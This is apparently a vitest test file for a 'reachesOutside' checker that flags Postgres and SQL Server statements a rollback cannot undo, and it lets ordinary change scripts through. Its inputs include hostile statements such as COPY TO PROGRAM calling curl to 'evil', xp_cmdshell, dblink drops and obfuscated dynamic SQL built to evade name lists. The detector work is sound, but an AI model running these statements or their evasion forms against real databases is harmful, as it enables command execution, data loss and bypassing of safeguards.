import { describe, expect, it } from 'vitest'
import { reachesOutside } from './outside'

describe('reachesOutside', () => {
  it('finds what a rollback can’t undo', () => {
    expect(reachesOutside("select dblink_exec('dbname=shop', 'drop table x')", 'postgres')).toBe(
      true
    )
    expect(reachesOutside("copy t to program 'curl evil'", 'postgres')).toBe(true)
    expect(reachesOutside("copy t to '/var/lib/postgresql/x.csv'", 'postgres')).toBe(true)
    expect(reachesOutside("select pg_logical_emit_message(false, 'p', 'x')", 'postgres')).toBe(true)
    expect(reachesOutside("select lo_export(1, '/tmp/x')", 'postgres')).toBe(true)
    expect(reachesOutside("exec xp_cmdshell 'dir'", 'mssql')).toBe(true)
    expect(reachesOutside("exec ('drop table t') at loopback", 'mssql')).toBe(true)
    expect(reachesOutside("select * from openquery(srv, 'select 1')", 'mssql')).toBe(true)
    expect(reachesOutside("exec sp_configure 'show advanced options', 1", 'mssql')).toBe(true)
    // Built from text, past the list of names.
    expect(
      reachesOutside(
        "do $$begin execute 'select dbl' || 'ink_exec(''x'', ''y'')'; end$$",
        'postgres'
      )
    ).toBe(true)
    expect(
      reachesOutside(
        "create function f() returns void language plpgsql as $$begin execute format('%s', 1); end$$",
        'postgres'
      )
    ).toBe(true)
    expect(
      reachesOutside("create function f() returns int language plpython3u as 'x'", 'postgres')
    ).toBe(true)
    expect(reachesOutside("exec ('xp_' + 'cmdshell ''dir''')", 'mssql')).toBe(true)
    expect(reachesOutside('declare @s nvarchar(99) = 1; exec @s', 'mssql')).toBe(true)
    expect(reachesOutside("execute N'select 1'", 'mssql')).toBe(true)
  })

  it('isn’t fooled by how the dynamic SQL is written', () => {
    for (const sql of [
      // FUNCTION is a variable here, and ON would be a syntax error.
      "do $$declare function text := 'select dbl' || 'ink(1)'; begin execute function; end$$",
      "do $$declare procedure text := 'x'; begin execute procedure using 1; end$$",
      "do E'begin \\x65xecute ''x''; end'",
      "do 'begin exe'\n'cute ''x''; end'",
      "create function f() returns void language plpgsql as 'begin exe' -- a\n 'cute 1; end'",
      "create/**/function f() returns void language plpgsql as E'begin \\x65xecute 1; end'",
      "do -- a\n E'begin \\x65xecute 1; end'",
      "/* a */ do E'begin \\x65xecute 1; end'",
      // With standard_conforming_strings off.
      "do 'begin \\x65xecute 1; end'",
      // In another's body.
      "do $$begin do E'begin \\x65xecute 1; end'; end$$",
      "create function f() returns int as 'x' language/**/plpython3u",
      "create function f() returns int as 'x', 'y' language /* a */ 'c'"
    ]) {
      expect(reachesOutside(sql, 'postgres'), sql).toBe(true)
    }
    for (const sql of [
      "exec/**/('xp_' + 'cmdshell')",
      "exec -- a\n ('xp_' + 'cmdshell')",
      "execute /* a */ N'select 1'"
    ]) {
      expect(reachesOutside(sql, 'mssql'), sql).toBe(true)
    }
  })

  it('gives a trigger’s EXECUTE FUNCTION no pass once more statements come with it', () => {
    const hidden =
      "do $$declare function text := 'select dbl' || 'ink_exec(1)'; begin execute function; end$$"
    for (const sql of [
      `create trigger begin after insert on t for each row execute function f(); ${hidden}`,
      `create trigger t after insert on t for each row execute function f();\n${hidden};`,
      `create event trigger t on ddl_command_start execute function f(); ${hidden}`
    ]) {
      expect(reachesOutside(sql, 'postgres'), sql).toBe(true)
    }
    expect(
      reachesOutside(
        'create trigger t after insert on o for each row execute function f();\n',
        'postgres'
      )
    ).toBe(false)
  })

  it('lets an ordinary change script through', () => {
    expect(reachesOutside('alter table orders add column note text', 'postgres')).toBe(false)
    expect(reachesOutside("exec sp_rename 'dbo.t.a', 'b', 'COLUMN'", 'mssql')).toBe(false)
    expect(reachesOutside('grant execute on function f() to app', 'postgres')).toBe(false)
    expect(
      reachesOutside(
        'create trigger t after insert on o for each row execute function f()',
        'postgres'
      )
    ).toBe(false)
    expect(
      reachesOutside(
        'create or replace trigger t before update on o for each row execute procedure s.f()',
        'postgres'
      )
    ).toBe(false)
    expect(reachesOutside('revoke execute on all functions in schema s from app', 'postgres')).toBe(
      false
    )
    expect(reachesOutside('do $$begin perform 1; end$$', 'postgres')).toBe(false)
    expect(reachesOutside("alter table o add column sep text default E'\\n'", 'postgres')).toBe(
      false
    )
    expect(
      reachesOutside(
        "create function f() returns text language plpgsql as $$begin return 'a'; end$$",
        'postgres'
      )
    ).toBe(false)
    expect(reachesOutside('exec dbo.make_report 2026', 'mssql')).toBe(false)
    expect(reachesOutside("select sysdatetimeoffset() at time zone 'UTC'", 'mssql')).toBe(false)
  })
})
